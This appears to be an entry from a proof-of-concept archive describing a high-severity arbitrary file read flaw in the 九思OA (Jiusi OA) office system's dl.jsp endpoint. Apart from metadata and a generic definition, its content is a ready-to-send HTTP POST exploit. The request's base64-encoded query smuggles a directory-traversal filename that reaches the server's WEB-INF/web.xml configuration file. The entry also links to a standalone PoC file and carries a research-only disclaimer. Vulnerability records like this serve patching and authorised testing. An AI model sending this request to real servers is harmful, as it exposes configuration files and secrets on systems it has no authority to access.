---
title: 九思OA dl.jsp 任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 九思
product: 九思OA
published: '2024-11-13'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/661395fd-494f-4526-a155-772620d45ab3
biupoc_url: https://poc.biu.life/ti/YpHIh_faWN1UraCCg-uWhscb36yEhnPgYyDQGKB6_mxcjy9euLvQmN_Stw6ZMyQONGFTFR9qu3UWVI8-3pRI1OnWAg
references: []
---

# 九思OA dl.jsp 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YpHIh_faWN1UraCCg-uWhscb36yEhnPgYyDQGKB6_mxcjy9euLvQmN_Stw6ZMyQONGFTFR9qu3UWVI8-3pRI1OnWAg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：九思OA
- **收录日期**：2024-11-13
- **PoC 状态**：Public

## 描述

文件读取漏洞是指攻击者通过某种方式获取对系统文件的读取权限，从而访问敏感信息，如配置文件、源代码、用户数据等。这种漏洞通常是由于应用程序未正确实施权限控制或者未对用户输入进行充分过滤和验证导致的。

## PoC

```http
POST /jsoa/dl.jsp?JkZpbGVOYW1lPS4uLy4uLy4uL1dFQi1JTkYvd2ViLnhtbCZwYXRoPS9h HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/101.0.4951.41 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Accept-Encoding: gzip
Connection: close
```

独立文件：[`pocs/2024/2024_九思oa-dl-jsp-任意文件读取漏洞.http`](../../pocs/2024/2024_九思oa-dl-jsp-任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/661395fd-494f-4526-a155-772620d45ab3
- 无
